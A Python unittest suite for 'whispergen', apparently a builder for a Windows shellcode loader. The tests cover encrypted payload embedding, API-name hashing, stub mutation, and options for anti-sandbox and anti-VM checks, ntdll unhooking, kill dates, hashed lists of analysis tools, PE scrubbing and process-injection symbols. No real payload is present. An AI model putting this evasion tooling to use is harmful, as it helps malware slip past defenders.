#!/usr/bin/env python3
"""
whispergen self-checks:  python3 -m unittest -v tests/test_whispergen.py

Covers the self-test (known answers), the generated files (round-trip of the embedded payload, seeded hashes for
every algorithm, stub layout, allocation candidates, masked string blobs), --rename, the CLI (help groups, every
validation error, presets), the project copy / vcxproj patch for both EXE forms and the DLL (also from a reformatted
template), Makefile / README.generated.md, the PE scrub, a mocked --build and a real cross build (the subsystem of
the built PE), the line endings of a generation (LF on every platform), the repository's own default build (the
committed Makefile, README.generated.md and Generated.h / Generated.c are what the tool writes today), - through
gcc - the C implementations in WhisperLoader/WlCrypto.c against the arrays a fresh build emitted, the loader's
sources read directly (raw syscall stack slots, the RDRAND feature bit, DBG() format strings) and the example
payload in examples/ (assembled from source; emulated when the `unicorn` package is installed).
"""
import atexit
import contextlib
import hashlib
import io
import os
import random
import re
import shlex
import shutil
import struct
import subprocess
import sys
import tempfile
import unittest
import xml.etree.ElementTree
from datetime import datetime, timezone
from pathlib import Path
from unittest import mock

REPO = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(REPO / "tools"))
import whispergen as wf  # noqa: E402

PLAIN = bytes((i * 197 + (i * i) // 3) % 256 for i in range(404))             # synthetic: no payload sample is kept in the repo
_PAYLOAD_DIR = tempfile.mkdtemp(prefix="whispergen-tests-")                   # the file the CLI reads lives outside the repo
atexit.register(shutil.rmtree, _PAYLOAD_DIR, ignore_errors=True)
BIN = Path(_PAYLOAD_DIR) / "payload.bin"
BIN.write_bytes(PLAIN)
KEY = bytes(range(32))
REGS = {0: "rax", 1: "rcx", 2: "rdx", 8: "r8", 9: "r9"}
TEMPLATE_SYMBOLS = ["WlAllocLocal", "WlRand32", "HashStringA", "InitializeFunctionsGlobal", "RunSyscall", "SetSSn",
                    "g_Syscalls", "g_WinAPIs", "WL_IS_DLL", "WLH_NTCLOSE", "FindTpInjectTargetProcess", "GrandparentMain",
                    "WriteMemoryViaThreadNameApc", "wSystemCallNumber", "g_qGadgetQwordAddress"]


def run_cli(args):
    """whispergen.main() in-process; returns (exit code, stdout, stderr)."""
    out, err = io.StringIO(), io.StringIO()
    code = None
    try:
        with contextlib.redirect_stdout(out), contextlib.redirect_stderr(err):
            code = wf.main(args)
    except SystemExit as exc:
        code = exc.code
    return code, out.getvalue(), err.getvalue()


def gen(args):
    parser, ns = wf.parse_args(args + ["--bin", str(BIN)])            # presets included, like main()
    wf.validate(ns, parser)
    return wf.generate(ns, args)


def parse_c_array(text, name):
    m = re.search(re.escape(name) + r"\s*\[[^\]]*\]\s*=\s*\{(.*?)\};", text, re.S)
    return bytes(int(h, 16) for h in re.findall(r"0x([0-9A-Fa-f]{2})\b", m.group(1)))


def parse_c_u32_array(text, name):
    m = re.search(re.escape(name) + r"\s*\[[^\]]*\]\s*=\s*\{(.*?)\};", text, re.S)
    return tuple(int(v, 16) for v in re.findall(r"0x([0-9A-F]{8})", m.group(1)))


def macro(text, name):
    m = re.search(rf"#define {re.escape(name)}\s+(\S+)", text)
    return m.group(1)


def aes256_cbc_decrypt(key, iv, data):
    """Independent CBC decrypt on top of the generator's table / key-schedule helpers."""
    sbox, inv_sbox, rcon = wf.aes_tables()
    rk = wf._expand_key(sbox, rcon, key)
    gf = wf._gfmul
    prev, out = list(iv), bytearray()
    for i in range(0, len(data), 16):
        s = [data[i + j] ^ rk[14 * 16 + j] for j in range(16)]
        for r in range(13, -1, -1):
            t = [s[j + 4 * ((c - j) % 4)] for c in range(4) for j in range(4)]       # InvShiftRows
            t = [inv_sbox[b] for b in t]                                              # InvSubBytes
            t = [t[j] ^ rk[16 * r + j] for j in range(16)]                            # AddRoundKey
            if r:
                for c in range(4):                                                    # InvMixColumns
                    a0, a1, a2, a3 = t[4 * c:4 * c + 4]
                    t[4 * c:4 * c + 4] = [gf(a0, 14) ^ gf(a1, 11) ^ gf(a2, 13) ^ gf(a3, 9),
                                         gf(a0, 9) ^ gf(a1, 14) ^ gf(a2, 11) ^ gf(a3, 13),
                                         gf(a0, 13) ^ gf(a1, 9) ^ gf(a2, 14) ^ gf(a3, 11),
                                         gf(a0, 11) ^ gf(a1, 13) ^ gf(a2, 9) ^ gf(a3, 14)]
            s = t
        out += bytes(s[j] ^ prev[j] for j in range(16))
        prev = data[i:i + 16]
    return bytes(out)


def disassemble(code):
    """objdump -M intel on raw bytes -> [(mnemonic+operands, comment)] (byte continuation lines skipped)."""
    with tempfile.NamedTemporaryFile(delete=False) as f:
        f.write(code)
        path = f.name
    try:
        r = subprocess.run(["objdump", "-D", "-b", "binary", "-m", "i386:x86-64", "-M", "intel", path],
                           capture_output=True, text=True, check=True)
    finally:
        os.unlink(path)
    out = []
    for line in r.stdout.splitlines():
        m = re.match(r"^\s*[0-9a-f]+:\t[0-9a-f ]+\t(.*)$", line)
        if m:
            insn, _, comment = m.group(1).partition("#")
            out.append((" ".join(insn.split()), comment.strip()))
    return out


def synthetic_pe() -> bytearray:
    """A minimal PE32+ image with a Rich header, a timestamp, one section, an export directory and a Debug directory."""
    pe = bytearray(0x400)
    pe[0:2] = b"MZ"
    struct.pack_into("<I", pe, 0x3C, 0x100)
    pe[0x80:0xF0] = b"Rich" + bytes(range(0xEC))
    pe[0x100:0x104] = b"PE\x00\x00"
    struct.pack_into("<H", pe, 0x106, 1)
    struct.pack_into("<I", pe, 0x108, 0xDEADBEEF)
    struct.pack_into("<H", pe, 0x114, 240)
    struct.pack_into("<H", pe, 0x118, 0x20B)
    opt = 0x118                                                           # the optional header
    struct.pack_into("<I", pe, opt + 64, 0x12345678)                      # CheckSum
    struct.pack_into("<I", pe, opt + 108, 16)                             # NumberOfRvaAndSizes
    dd = opt + 112                                                        # the data directories
    struct.pack_into("<II", pe, dd, 0x1000, 0x28)                         # 0: the export directory, at file offset 0x200
    struct.pack_into("<II", pe, dd + 48, 0x1140, 28)                      # 6: the Debug directory, one entry at file offset 0x340
    sec = opt + 240
    struct.pack_into("<IIII", pe, sec + 8, 0x200, 0x1000, 0x200, 0x200)    # VirtualSize, VirtualAddress, SizeOfRawData, PointerToRawData
    struct.pack_into("<I", pe, 0x200 + 4, 0xCAFEBABE)                     # IMAGE_EXPORT_DIRECTORY.TimeDateStamp
    struct.pack_into("<III", pe, 0x340 + 16, 16, 0x1180, 0x380)            # SizeOfData, AddressOfRawData, PointerToRawData
    pe[0x380:0x390] = b"RSDSobfuscate.pdb"                                # the CodeView record: the PDB path
    struct.pack_into("<II", pe, dd + 16, 0x1100, 0x20)                     # 2: the resource directory, at file offset 0x300
    struct.pack_into("<I", pe, 0x304, 0xFEEDFACE)                          # IMAGE_RESOURCE_DIRECTORY.TimeDateStamp
    return pe


class ScratchDir(unittest.TestCase):
    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.tmp = Path(self._tmp.name)

    def tearDown(self):
        self._tmp.cleanup()

    def clone_repo(self):
        """A throwaway copy of the repo for --in-place (tools/whispergen.py derives every path from REPO / WL_DIR)."""
        root = self.tmp / "repo"
        (root / "WhisperLoader").mkdir(parents=True)
        for name in ("WhisperLoader.sln", "LICENSE", "NOTICE", "README.md"):
            shutil.copy2(REPO / name, root / name)
        for src in (REPO / "WhisperLoader").iterdir():
            if src.is_file():
                shutil.copy2(src, root / "WhisperLoader" / src.name)
        return root


class Selftest(ScratchDir):
    def test_selftest_passes(self):
        ok, report = wf.selftest()
        self.assertTrue(ok, report)
        self.assertEqual(len(report), 9)
        self.assertTrue(all(r.startswith("PASS ") for r in report), report)

    def test_generation_refuses_a_failing_cipher(self):
        real = wf.aes256_cbc_encrypt

        def broken(key, iv, data):
            return bytes(b ^ 1 for b in real(key, iv, data))

        with mock.patch.object(wf, "aes256_cbc_encrypt", broken):
            self.assertEqual(run_cli(["--selftest"])[0], 1)
            code, _, err = run_cli(["--bin", str(BIN), "-o", str(self.tmp / "x")])
        self.assertEqual(code, 1)
        self.assertIn("FAIL AES-256-CBC", err)
        self.assertFalse((self.tmp / "x").exists())                      # nothing generated from a failing cipher

    def test_selftest_cli(self):
        code, out, _ = run_cli(["--selftest"])
        self.assertEqual(code, 0)
        self.assertIn("PASS AES-256-CBC  NIST SP 800-38A F.2.5", out)
        self.assertIn("PASS jenkins", out)
        self.assertIn("selftest PASS", out)


class Crypto(unittest.TestCase):
    def test_aes_kat(self):
        key = bytes.fromhex("000102030405060708090a0b0c0d0e0f101112131415161718191a1b1c1d1e1f")
        blk = bytes.fromhex("00112233445566778899aabbccddeeff")
        self.assertEqual(wf.aes256_cbc_encrypt(key, bytes(16), blk).hex(), "8ea2b7ca516745bfeafc49904b496089")

        key = bytes.fromhex("603deb1015ca71be2b73aef0857d77811f352c073b6108d72d9810a30914dff4")
        iv = bytes.fromhex("000102030405060708090a0b0c0d0e0f")
        pt = bytes.fromhex("6bc1bee22e409f96e93d7e117393172aae2d8a571e03ac9c9eb76fac45af8e51")
        ct = wf.aes256_cbc_encrypt(key, iv, pt)
        self.assertEqual(ct[:16].hex(), "f58c4c04d6e5f1ba779eabfb5f7bfbd6")
        self.assertEqual(ct[16:].hex(), "9cfc4e967edb808d679f777bc6702c7d")
        self.assertEqual(aes256_cbc_decrypt(key, iv, ct), pt)
        for bad in (b"", b"\x00" * 15):
            with self.assertRaises(ValueError):
                wf.aes256_cbc_encrypt(key, iv, bad)

    def test_sha256(self):
        self.assertEqual(hashlib.sha256(b"abc").hexdigest(), "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad")
        self.assertEqual(hashlib.sha256(b"").hexdigest(), "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855")
        h = hashlib.sha256(b"a")
        h.update(b"bc")
        self.assertEqual(h.hexdigest(), hashlib.sha256(b"abc").hexdigest())

    def test_crc32b_matches_repo_hasher(self):
        self.assertEqual(wf.crc32b(b"123456789"), 0xCBF43926)
        self.assertEqual(wf.crc32b(b"NtQuerySystemInformation"), 0x97FD2398)          # the hand-maintained define
        self.assertEqual(wf.crc32b(b"ntdll.dll", True), 0x84C05E40)
        self.assertEqual(wf.crc32b(b"rundll32.exe", True), wf.crc32b(b"RUNDLL32.EXE", True))

    def test_hash_vectors(self):
        """Published vectors for every algorithm (RFC 9923 FNV, York djb2, Jenkins one-at-a-time, CRC check value)."""
        self.assertEqual([wf.hash_units(s, "fnv1a", False, 0) for s in (b"", b"a", b"foobar")], [0x811C9DC5, 0xE40C292C, 0xBF9CF968])
        self.assertEqual(wf.hash_units(b"hello", "djb2", False, 0), 261238937)
        self.assertEqual(wf.hash_units(b"The quick brown fox jumps over the lazy dog", "jenkins", False, 0), 0x519E91F5)
        self.assertEqual(wf.hash_units(b"123456789", "crc32", False, 0), 0xCBF43926)
        self.assertEqual(wf.hash_units(b"", "jenkins", False, 0), 0)
        # the seed is XORed into the final value, the fold lowercases 'A'-'Z' only
        self.assertEqual(wf.hash_units(b"NtClose", "djb2", False, 0x10203040), wf.hash_units(b"NtClose", "djb2", False, 0) ^ 0x10203040)
        self.assertEqual(wf.hash_units(b"NTCLOSE", "djb2", True, 0), wf.hash_units(b"ntclose", "djb2", True, 0))


class GeneratedRoundTrip(ScratchDir):
    def check_round_trip(self, args, key=None):
        d = gen(args)
        hdr, src = wf.render_header(d), wf.render_source(d)
        secret, mask = parse_c_array(src, "g_WlSecret"), parse_c_array(src, "g_WlMask")
        iv, enc = parse_c_array(src, "g_WlIv"), parse_c_array(src, "g_WlEncPayload")
        self.assertEqual(len(secret), 32)
        self.assertEqual(len(mask), 32)
        self.assertEqual(bytes(a ^ b for a, b in zip(secret, mask)), d["key"])
        self.assertEqual(len(enc), d["enc_len"])
        self.assertEqual(len(enc) % 16, 0)
        self.assertNotEqual(enc[:len(PLAIN)], PLAIN)                            # nothing plaintext is embedded
        self.assertEqual(parse_c_array(src, "g_RestoreStubTemplate"), d["stub"]["bytes"])
        self.assertEqual(int(macro(hdr, "WL_PAYLOAD_LEN")), len(PLAIN))
        self.assertEqual(int(macro(hdr, "WL_ENC_LEN")), (len(PLAIN) + 15) & ~15)
        self.assertEqual(int(macro(hdr, "WL_PAYLOAD_CRC"), 16), wf.crc32b(PLAIN))
        self.assertEqual(aes256_cbc_decrypt(key or d["key"], iv, enc)[:len(PLAIN)], PLAIN)
        return d

    def test_plain_round_trip(self):
        self.check_round_trip(["--seed", "0x5151", "--key", KEY.hex()])

    def test_context_keyed_round_trip(self):
        d = self.check_round_trip(["--seed", "3", "--key", KEY.hex(), "--target", "CrossDeviceService.exe"],
                                  key=hashlib.sha256(KEY + "CROSSDEVICESERVICE.EXE".encode("utf-16-le")).digest())
        self.assertEqual(d["context_keyed"], 1)
        self.assertEqual(d["targets"], ["CrossDeviceService.exe"])
        # the raw key no longer opens it, and --no-context-key keeps it
        self.assertNotEqual(aes256_cbc_decrypt(KEY, parse_c_array(wf.render_source(d), "g_WlIv"),
                                               parse_c_array(wf.render_source(d), "g_WlEncPayload"))[:len(PLAIN)], PLAIN)
        d2 = self.check_round_trip(["--seed", "3", "--key", KEY.hex(), "--target", "CrossDeviceService.exe", "--no-context-key"])
        self.assertEqual(d2["context_keyed"], 0)

    def test_no_encrypt_embeds_the_raw_bytes(self):
        d = gen(["--seed", "5", "--no-encrypt", "--target", "a.exe,b.exe"])            # a list needs no context key now
        hdr, src = wf.render_header(d), wf.render_source(d)
        self.assertEqual((d["encrypt"], d["context_keyed"], d["enc_len"]), (0, 0, len(PLAIN)))
        self.assertEqual(macro(hdr, "WL_ENCRYPT"), "0")
        self.assertEqual(parse_c_array(src, "g_WlEncPayload"), PLAIN)
        self.assertEqual(parse_c_array(src, "g_WlSecret"), bytes(a ^ b for a, b in zip(d["secret"], d["mask"])))   # child messages still encrypt

    def test_no_shellcode_embeds_a_placeholder(self):
        """Without --shellcode a build embeds a single ret, so it carries no payload."""
        parser, ns = wf.parse_args(["--seed", "1", "--key", KEY.hex(), "-o", str(self.tmp / "ph")])
        wf.validate(ns, parser)
        d = wf.generate(ns, [])
        hdr, src = wf.render_header(d), wf.render_source(d)
        self.assertEqual((d["plain"], d["placeholder"], d["payload_len"], d["enc_len"]), (b"\xC3", 1, 1, 16))
        self.assertEqual((macro(hdr, "WL_PAYLOAD_LEN"), macro(hdr, "WL_ENC_LEN")), ("1", "16"))
        self.assertEqual(int(macro(hdr, "WL_PAYLOAD_CRC"), 16), wf.crc32b(b"\xC3"))
        self.assertEqual(aes256_cbc_decrypt(d["key"], parse_c_array(src, "g_WlIv"), parse_c_array(src, "g_WlEncPayload"))[:1], b"\xC3")
        self.assertEqual((d["stub_size"] + 1 + d["tail_pad"] + 8) % 2, 0)                # the wrapped buffer stays even
        self.assertIn("1-byte placeholder (ret)", wf.render_readme(ns, d, [], {}))

    def test_same_seed_is_reproducible(self):
        a, b = gen(["--seed", "0x5151"]), gen(["--seed", "0x5151"])
        self.assertEqual((a["key"], wf.render_header(a), wf.render_source(a)), (b["key"], wf.render_header(b), wf.render_source(b)))
        c = gen(["--seed", "0x5151", "--key", KEY.hex()])   # an explicit key replaces the seeded draw, the rest still follows the rng
        self.assertEqual(c["key"], KEY)
        self.assertNotEqual((c["mask"], c["iv"]), (a["mask"], a["iv"]))
        self.assertNotEqual(a["enc_payload"], c["enc_payload"])
        self.assertNotEqual(gen([])["key"], gen([])["key"])                          # no seed: the key is a fresh CSPRNG draw

    def test_hash_seed_avoids_zero_high_word(self):
        base = gen(["--seed", "0x5151", "--key", KEY.hex()])
        real = wf.api_hash
        hits = []

        def hooked(name, seed, alg="crc32"):
            # first pass: NtClose hashes to a value whose high word is zero
            if name == "NtClose" and not hits:
                hits.append(1)
                return real(name, seed, alg) & 0x0000FFFF
            return real(name, seed, alg)

        with mock.patch.object(wf, "api_hash", hooked):
            d = gen(["--seed", "0x5151", "--key", KEY.hex()])
        self.assertEqual(d["hash_seed"], (base["hash_seed"] + 1) & 0xFFFFFFFF)
        self.assertTrue(all(h >> 16 for _, h in d["api_hashes"] + d["module_hashes"]))


class StubLayout(unittest.TestCase):
    def test_mutation_shape(self):
        for seed in range(500):
            s = wf.build_stub(random.Random(seed), True, len(PLAIN))
            b = s["bytes"]
            e = b[s["entry_off"]]
            self.assertTrue(0x50 <= e <= 0x57 or (e == 0x41 and 0x50 <= b[s["entry_off"] + 1] <= 0x57), seed)
            self.assertEqual(b[s["imm64_off"] - 1], 0xB8 + (s["rb"] & 7), seed)
            self.assertEqual(b[s["imm64_off"]:s["imm64_off"] + 8], bytes(8), seed)
            self.assertEqual(b[s["data_off"]:s["data_off"] + 8], bytes(8), seed)
            self.assertLessEqual(s["data_off"], 15)
            self.assertGreaterEqual(s["entry_off"], s["data_off"] + 8)
            d32 = struct.unpack_from("<i", b, s["rip_off"])[0]
            self.assertEqual(s["data_off"], s["rip_off"] + 4 + d32, seed)
            self.assertEqual((len(b) + len(PLAIN) + s["tail_pad"] + 8) % 2, 0, seed)
            self.assertLess(s["imm64_off"] + 8, len(b))

    def test_fixed_layout(self):
        s = wf.build_stub(random.Random(1), False, len(PLAIN))
        self.assertEqual(s["bytes"], wf.ORIGINAL_STUB)
        self.assertEqual((s["data_off"], s["entry_off"], s["imm64_off"]), (0, 8, 0x16))
        self.assertEqual(len(s["bytes"]), 0x23)
        self.assertEqual(s["tail_pad"], (len(PLAIN) + 0x23 + 8) & 1)

    @unittest.skipUnless(shutil.which("objdump"), "objdump not available")
    def test_disassembly(self):
        for seed in range(120):
            s = wf.build_stub(random.Random(seed), True, len(PLAIN))
            ra, rb = REGS[s["ra"]], REGS[s["rb"]]
            insns = disassemble(s["bytes"][s["entry_off"]:])
            core = [i for i, _ in insns if not (i.startswith("nop") or i.startswith("xchg") or i.startswith("rex.W"))]
            comments = {i: c for i, c in insns}
            self.assertEqual(core[0], f"push {ra}", seed)
            self.assertEqual(core[1], f"push {rb}", seed)
            self.assertEqual(core[-2], f"pop {rb}", seed)
            self.assertEqual(core[-1], f"pop {ra}", seed)
            mid = core[2:-2]
            target = (s["data_off"] - s["entry_off"]) & 0xFFFFFFFFFFFFFFFF
            if mid[0].startswith("lea"):
                self.assertEqual(int(comments[mid[0]], 16), target, seed)
                self.assertTrue(mid[0].startswith(f"lea {ra},[rip"), seed)
                self.assertEqual(mid[1], f"mov {ra},QWORD PTR [{ra}]", seed)
                mid = mid[2:]
            else:
                self.assertEqual(int(comments[mid[0]], 16), target, seed)
                self.assertTrue(mid[0].startswith(f"mov {ra},QWORD PTR [rip"), seed)
                mid = mid[1:]
            self.assertEqual(mid, [f"movabs {rb},0x0", f"mov QWORD PTR [{rb}],{ra}"], seed)


class GeneratedContract(unittest.TestCase):
    CONTRACT = ["WL_DEBUG", "WL_ENCRYPT", "WL_HASH_ALG", "WL_HASH_SEED", "SPAWN_HARDENED_CHILDREN", "TNC_WAIT_TIMEOUT_MS",
                "WL_AUTOSTART", "WL_PAYLOAD_LEN", "WL_ENC_LEN", "WL_PAYLOAD_CRC", "WL_CONTEXT_KEYED", "WL_STR_MASK",
                "WL_TARGET_COUNT", "WL_EXCLUDE_COUNT", "WL_INTERACTIVE", "WL_SLEEP_MS_MIN", "WL_SLEEP_MS_MAX", "WL_SLEEP_BASE_MS",
                "WL_CHUNK_DELAY_MS_MIN", "WL_CHUNK_DELAY_MS_MAX", "WL_FLIP_DELAY_MS_MIN", "WL_FLIP_DELAY_MS_MAX",
                "WL_OS_BUILD_MIN", "WL_OS_BUILD_MAX", "WL_NOTBEFORE_FT", "WL_KILLDATE_FT", "WL_WIPE_HEADERS",
                "WL_PAGE_ORDER_RANDOM", "WL_CHUNK_RANDOM", "WL_ALLOC_CANDIDATE_COUNT", "WL_NO_VM", "WL_VM_VENDOR_COUNT",
                "WL_HV_VENDOR_COUNT", "WL_ANTI_PARENT", "WL_PARENT_COUNT", "WL_UNHOOK_NTDLL", "WL_SANDBOX_CHECKS",
                "WL_MIN_UPTIME_MIN", "WL_MIN_CPUS", "WL_MIN_RAM_GB", "WL_MIN_DISK_GB", "WL_MIN_PROCESS_COUNT",
                "WL_TOOL_HASH_COUNT", "WL_USER_HASH_COUNT", "WL_ROLE_WRITER", "WL_ROLE_FLIPPER", "WL_IS_DLL",
                "WL_EXPORT_COUNT", "WL_RUNDLL32_HASH", "WL_STUB_SIZE", "WL_STUB_DATA_OFFSET", "WL_STUB_ENTRY_OFFSET",
                "WL_STUB_IMM64_OFFSET", "WL_TAIL_PAD", "WL_VM_VENDOR_BYTES"]
    EXTERNS = ["WL_TARGET_HASHES", "WL_EXCLUDE_HASHES", "WL_TOOL_HASHES", "WL_USER_HASHES", "WL_PARENT_HASHES",
               "WL_HV_VENDOR_HASHES", "WL_ALLOC_CANDIDATES", "g_WlSecret", "g_WlMask", "g_WlIv", "g_WlMsgIv",
               "g_WlEncPayload", "g_WlVmVendors", "g_RestoreStubTemplate"]

    def test_macros(self):
        d = gen(["--seed", "0x5151", "--key", KEY.hex()])
        hdr = wf.render_header(d)
        for name in self.CONTRACT:
            self.assertIn(f"#define {name} ", hdr, name)
        for sym in self.EXTERNS:
            self.assertRegex(hdr, rf"extern const \w+\s+{sym}\[\w*\]")
        self.assertEqual(hdr.count("#pragma once"), 1)
        self.assertNotIn("#include", hdr)                  # the header relies on Common.h's include order
        for name in ("WL_NOTBEFORE_FT", "WL_KILLDATE_FT"):
            self.assertRegex(macro(hdr, name), r"^0x[0-9A-F]{16}ull$")      # 'ui64' is MSVC-only

    def test_defaults_and_switches(self):
        d = gen(["--seed", "1", "--key", KEY.hex()])
        self.assertEqual((d["debug"], d["encrypt"], d["anti_sandbox"], d["no_vm"], d["anti_parent"], d["unhook_ntdll"]), (0, 1, 0, 0, 0, 0))
        self.assertEqual((d["context_keyed"], d["harden_children"], d["tnc_timeout_ms"], d["sleep_base_ms"], d["autostart"], d["interactive"]), (0, 1, 5000, 0, 0, 0))
        self.assertEqual((d["wipe_headers"], d["page_order_random"], d["chunk_random"], d["is_dll"]), (1, 1, 1, 1))   # the DLL is the default
        self.assertEqual((d["format"], d["file_name"], d["exports"], d["parents"], d["hash_alg"]), ("dll", "WhisperLoader.dll", ["Execute"], ["explorer.exe"], "crc32"))
        self.assertEqual((d["sleep_ms"], d["chunk_delay_ms"], d["flip_delay_ms"], d["os_build"]), ((0, 0), (0, 0), (0, 0), (0, 0)))
        self.assertEqual((d["notbefore_ft"], d["killdate_ft"]), (0, 0))
        self.assertEqual((d["min_uptime"], d["min_cpus"], d["min_ram_gb"], d["min_disk_gb"], d["min_procs"]), (10, 2, 4, 60, 25))
        self.assertNotEqual(d["role_writer"], d["role_flipper"])
        self.assertEqual(gen(["--seed", "1", "--key", KEY.hex(), "--exe"])["is_dll"], 0)
        self.assertEqual(gen(["--seed", "1", "--key", KEY.hex(), "--dll"])["is_dll"], 1)
        d = gen(["--seed", "1", "--key", KEY.hex(), "--interactive"])
        self.assertEqual((d["interactive"], macro(wf.render_header(d), "WL_INTERACTIVE")), (1, "1"))

        d = gen(["--seed", "1", "--key", KEY.hex(), "--anti-sandbox", "--anti-vm", "--anti-parent", "--parent", "cmd.exe,PowerShell.exe",
                 "--unhook-ntdll", "--debug", "--sleep-base", "3000", "--timeout", "9000", "--no-harden", "--autostart",
                 "--sleep", "5-10", "--chunk-delay", "0-20", "--flip-delay", "50-150", "--os-build", "19041-26200",
                 "--killdate", "2027-01-01", "--notbefore", "2026-01-01", "--no-wipe-headers", "--no-page-order",
                 "--no-chunk-random", "--min-cpus", "8", "--min-procs", "40", "--exports", "Run,Start", "--sleep-base", "7000"])
        self.assertEqual((d["debug"], d["anti_sandbox"], d["no_vm"], d["anti_parent"], d["unhook_ntdll"], d["autostart"]), (1, 1, 1, 1, 1, 1))
        self.assertEqual(d["parents"], ["cmd.exe", "PowerShell.exe"])
        self.assertEqual((d["harden_children"], d["tnc_timeout_ms"], d["sleep_base_ms"]), (0, 9000, 7000))   # the last --sleep-base wins
        self.assertEqual((d["wipe_headers"], d["page_order_random"], d["chunk_random"]), (0, 0, 0))
        self.assertEqual(d["sleep_ms"], (5000, 10000))
        self.assertEqual(d["chunk_delay_ms"], (0, 20))
        self.assertEqual(d["flip_delay_ms"], (50, 150))
        self.assertEqual(d["os_build"], (19041, 26200))
        self.assertEqual((d["min_cpus"], d["min_procs"]), (8, 40))
        self.assertEqual(d["exports"], ["Run", "Start"])
        self.assertEqual(d["notbefore_ft"], int((datetime(2026, 1, 1, tzinfo=timezone.utc) - wf.FILETIME_EPOCH).total_seconds()) * 10_000_000)
        self.assertEqual(d["killdate_ft"], int((datetime(2027, 1, 1, 23, 59, 59, tzinfo=timezone.utc) - wf.FILETIME_EPOCH).total_seconds()) * 10_000_000)
        self.assertEqual(gen(["--seed", "1", "--key", KEY.hex(), "--os-build", "19041"])["os_build"], (19041, 19041))

    def test_api_and_module_hashes(self):
        d = gen(["--seed", "7", "--key", KEY.hex()])
        hdr = wf.render_header(d)
        self.assertEqual(len(wf.API_NAMES), 51)
        self.assertEqual(len(wf.MODULE_NAMES), 2)
        self.assertNotIn("RtlInitUnicodeString", wf.API_NAMES)
        for name in ("NtCreateFile", "NtCreateSection", "NtMapViewOfSection", "NtUnmapViewOfSection",            # --unhook-ntdll
                     "NtCreateIoCompletion", "NtCreateWorkerFactory",                                           # runtime type indexes
                     "NtOpenProcessToken", "NtQueryInformationToken"):                                          # --interactive
            self.assertIn(name, wf.API_NAMES)
        for name in wf.API_NAMES:
            self.assertEqual(int(macro(hdr, "WLH_" + wf.to_token(name)), 16), wf.api_hash(name, d["hash_seed"]) , name)
        for name in wf.MODULE_NAMES:
            self.assertEqual(int(macro(hdr, "WLH_" + wf.to_token(name)), 16), wf.name_hash(name, d["hash_seed"]), name)
        values = [int(v, 16) for v in re.findall(r"#define WLH_\w+\s+0x([0-9A-F]{8})", hdr)]
        self.assertEqual(len(values), 53)
        self.assertTrue(all(v >> 16 for v in values))
        self.assertEqual(int(macro(hdr, "WL_RUNDLL32_HASH"), 16), wf.name_hash("rundll32.exe", d["hash_seed"]))
        self.assertEqual(int(macro(hdr, "WL_HASH_SEED"), 16), d["hash_seed"])

    def test_hash_algorithms(self):
        """--hash-algo selects the per-build algorithm; every emitted value follows it and none lands in the ordinal range."""
        seen = {}
        for alg, alg_id in wf.HASH_ALG_IDS.items():
            d = gen(["--seed", "7", "--key", KEY.hex(), "--hash-algo", alg])
            hdr, src = wf.render_header(d), wf.render_source(d)
            self.assertEqual((d["hash_alg"], macro(hdr, "WL_HASH_ALG")), (alg, str(alg_id)))
            for name in wf.API_NAMES:
                self.assertEqual(int(macro(hdr, "WLH_" + wf.to_token(name)), 16), wf.api_hash(name, d["hash_seed"], alg), (alg, name))
            for name in wf.MODULE_NAMES:
                self.assertEqual(int(macro(hdr, "WLH_" + wf.to_token(name)), 16), wf.name_hash(name, d["hash_seed"], alg), (alg, name))
            values = [int(v, 16) for v in re.findall(r"#define WLH_\w+\s+0x([0-9A-F]{8})", hdr)]
            self.assertTrue(all(v >> 16 for v in values), alg)
            seen[alg] = values
            # the name lists follow the same algorithm
            self.assertEqual(parse_c_u32_array(src, "WL_TOOL_HASHES"), tuple(wf.name_hash(n, d["hash_seed"], alg) for n in wf.TOOL_NAMES))
            self.assertEqual(parse_c_u32_array(src, "WL_PARENT_HASHES"), tuple(wf.name_hash(n, d["hash_seed"], alg) for n in wf.DEFAULT_PARENTS))
        self.assertEqual(len({tuple(v) for v in seen.values()}), 4)              # each algorithm gives its own constants
        seed = gen(["--seed", "7", "--key", KEY.hex()])["hash_seed"]
        self.assertEqual(seen["crc32"], [wf.crc32b(n.encode()) ^ seed for n in wf.API_NAMES] + [wf.crc32b(n.encode(), True) ^ seed for n in wf.MODULE_NAMES])
        randoms = [gen(["--seed", "11", "--hash-algo", "random"])["hash_alg"] for _ in range(2)]
        self.assertEqual(randoms[0], randoms[1])                                 # 'random' is drawn from the seeded rng
        self.assertIn(randoms[0], wf.HASH_ALGS)

    def test_name_lists_follow_the_hash_algorithm(self):
        d = gen(["--seed", "9", "--key", KEY.hex(), "--hash-algo", "jenkins", "--target", "CrossDeviceService.exe,notepad.exe",
                 "--no-context-key", "--exclude", "foo.exe", "--anti-parent"])
        src = wf.render_source(d)
        targets = parse_c_u32_array(src, "WL_TARGET_HASHES")
        excludes = parse_c_u32_array(src, "WL_EXCLUDE_HASHES")
        self.assertEqual(targets[0], wf.name_hash("crossdeviceservice.exe", d["hash_seed"], "jenkins"))     # UTF-16 units == bytes for ASCII
        self.assertEqual(targets[1], wf.name_hash("NOTEPAD.exe", d["hash_seed"], "jenkins"))
        self.assertEqual(excludes[0], wf.name_hash("foo.exe", d["hash_seed"], "jenkins"))
        tools = parse_c_u32_array(src, "WL_TOOL_HASHES")
        self.assertEqual(tools[0], wf.name_hash("PROCmon.EXE", d["hash_seed"], "jenkins"))     # ASCII case folding on both sides
        users = parse_c_u32_array(src, "WL_USER_HASHES")
        self.assertEqual(users, tuple(wf.name_hash(u, d["hash_seed"], "jenkins") for u in wf.USER_NAMES))
        self.assertEqual(parse_c_u32_array(wf.render_source(gen(["--seed", "1", "--key", KEY.hex()])), "WL_TARGET_HASHES"), (0,))

    def test_string_blobs_carry_no_plaintext(self):
        """VM vendor strings are XOR-masked, hypervisor vendors are compared through their CRC: no name in the binary."""
        d = gen(["--seed", "4", "--key", KEY.hex(), "--anti-vm"])
        hdr, src = wf.render_header(d), wf.render_source(d)
        blob = parse_c_array(src, "g_WlVmVendors")
        self.assertEqual(int(macro(hdr, "WL_VM_VENDOR_BYTES")), len(blob))
        self.assertEqual(bytes(b ^ d["str_mask"] for b in blob), b"".join(s.encode() + b"\0" for s in wf.VM_VENDOR_STRINGS))
        self.assertEqual(macro(hdr, "WL_STR_MASK"), f"0x{d['str_mask']:02X}")
